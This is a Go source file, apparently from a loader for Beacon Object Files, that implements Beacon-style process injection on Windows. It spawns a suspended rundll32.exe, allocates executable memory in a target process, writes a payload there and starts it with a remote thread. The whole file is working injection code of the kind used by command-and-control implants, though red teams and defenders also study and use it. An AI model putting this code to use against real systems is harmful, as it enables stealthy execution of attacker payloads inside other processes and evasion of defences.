//go:build windows

package bof

import "unsafe"

const (
	createSuspended  = 0x00000004
	processAllAccess = 0x001fffff
	startupInfoSize  = 104
	processInfoSize  = 24
)

var (
	procCreateProcessA     = modKernel32.NewProc("CreateProcessA")
	procOpenProcess        = modKernel32.NewProc("OpenProcess")
	procVirtualAllocEx     = modKernel32.NewProc("VirtualAllocEx")
	procWriteProcessMemory = modKernel32.NewProc("WriteProcessMemory")
	procCreateRemoteThread = modKernel32.NewProc("CreateRemoteThread")
	procResumeThread       = modKernel32.NewProc("ResumeThread")
	procTerminateProcess   = modKernel32.NewProc("TerminateProcess")
)

// spawnPath is deliberately fixed: the SDK contract documents that
// BeaconGetSpawnTo/BeaconSpawnTemporaryProcess always use rundll32.exe and
// there is no spawnto configuration entry. A BOF that needs another host
// process has to create it itself.
func spawnPath(x86 bool) string {
	if x86 {
		return `C:\Windows\SysWOW64\rundll32.exe`
	}
	return `C:\Windows\System32\rundll32.exe`
}

func resolveSpawnTo(x86Flag, buf, length uintptr) uintptr {
	n := int32(length)
	if buf == 0 || n <= 0 {
		return 0
	}
	path := []byte(spawnPath(x86Flag != 0))
	max := int(n - 1)
	if len(path) > max {
		path = path[:max]
	}
	dst := unsafe.Slice((*byte)(unsafe.Pointer(buf)), len(path)+1)
	copy(dst, path)
	dst[len(path)] = 0
	return 1
}

func spawnTemporaryProcess(x86Flag, ignoreToken, si, pi uintptr) uintptr {
	if pi == 0 {
		return 0
	}
	path, err := cstrBytes(spawnPath(x86Flag != 0))
	if err != nil {
		return 0
	}
	siPtr := si
	if siPtr == 0 {
		p, err := allocNative(startupInfoSize, pageReadWrite)
		if err != nil {
			return 0
		}
		defer freeNative(p)
		*(*uint32)(unsafe.Pointer(p)) = startupInfoSize
		siPtr = p
	}
	// ignoreToken=false would require an impersonation token and
	// CreateProcessAsUser; the loader deliberately degrades to
	// CreateProcessA and documents the difference.
	r, _, _ := procCreateProcessA.Call(
		0,
		uintptr(unsafe.Pointer(&path[0])),
		0, 0, 0,
		createSuspended,
		0, 0,
		siPtr, pi,
	)
	if r != 0 {
		return 1
	}
	return 0
}

func injectInto(hProc, payload uintptr, pLen int32, arg uintptr, aLen int32) bool {
	if hProc == 0 || payload == 0 || pLen <= 0 {
		return false
	}
	size := pLen + aLen
	if size <= 0 {
		return false
	}
	base, _, _ := procVirtualAllocEx.Call(hProc, 0, uintptr(size), memCommit|memReserve, pageExecuteReadWrite)
	if base == 0 {
		return false
	}
	var written uintptr
	r, _, _ := procWriteProcessMemory.Call(hProc, base, payload, uintptr(pLen), uintptr(unsafe.Pointer(&written)))
	if r == 0 {
		return false
	}
	param := uintptr(0)
	if aLen > 0 && arg != 0 {
		r, _, _ = procWriteProcessMemory.Call(hProc, base+uintptr(pLen), arg, uintptr(aLen), uintptr(unsafe.Pointer(&written)))
		if r == 0 {
			return false
		}
		param = base + uintptr(pLen)
	}
	var thread uintptr
	r, _, _ = procCreateRemoteThread.Call(hProc, 0, 0, base, param, 0, uintptr(unsafe.Pointer(&thread)))
	if r == 0 {
		return false
	}
	if thread != 0 {
		procCloseHandle.Call(thread)
	}
	return true
}

func injectProcess(hProc, pid, payload, pLen, arg, aLen, artifact uintptr) uintptr {
	opened := false
	if hProc == 0 && int32(pid) > 0 {
		h, _, _ := procOpenProcess.Call(processAllAccess, pid)
		if h == 0 {
			return 0
		}
		hProc = h
		opened = true
	}
	if opened {
		defer procCloseHandle.Call(hProc)
	}
	if injectInto(hProc, payload, int32(pLen), arg, int32(aLen)) {
		return 1
	}
	return 0
}

func injectTemporaryProcess(pi, payload, pLen, arg, aLen, artifact uintptr) uintptr {
	if pi == 0 {
		return 0
	}
	hProc := *(*uintptr)(unsafe.Pointer(pi))
	hThread := *(*uintptr)(unsafe.Pointer(pi + 8))
	if hProc == 0 {
		return 0
	}
	if !injectInto(hProc, payload, int32(pLen), arg, int32(aLen)) {
		return 0
	}
	if hThread != 0 {
		procResumeThread.Call(hThread)
	}
	return 1
}

func cleanupProcess(pi uintptr) uintptr {
	if pi == 0 {
		return 0
	}
	hProc := *(*uintptr)(unsafe.Pointer(pi))
	hThread := *(*uintptr)(unsafe.Pointer(pi + 8))
	if hProc != 0 {
		procTerminateProcess.Call(hProc, 0)
	}
	if hThread != 0 {
		procCloseHandle.Call(hThread)
	}
	if hProc != 0 {
		procCloseHandle.Call(hProc)
	}
	copy(unsafe.Slice((*byte)(unsafe.Pointer(pi)), processInfoSize), make([]byte, processInfoSize))
	return 1
}
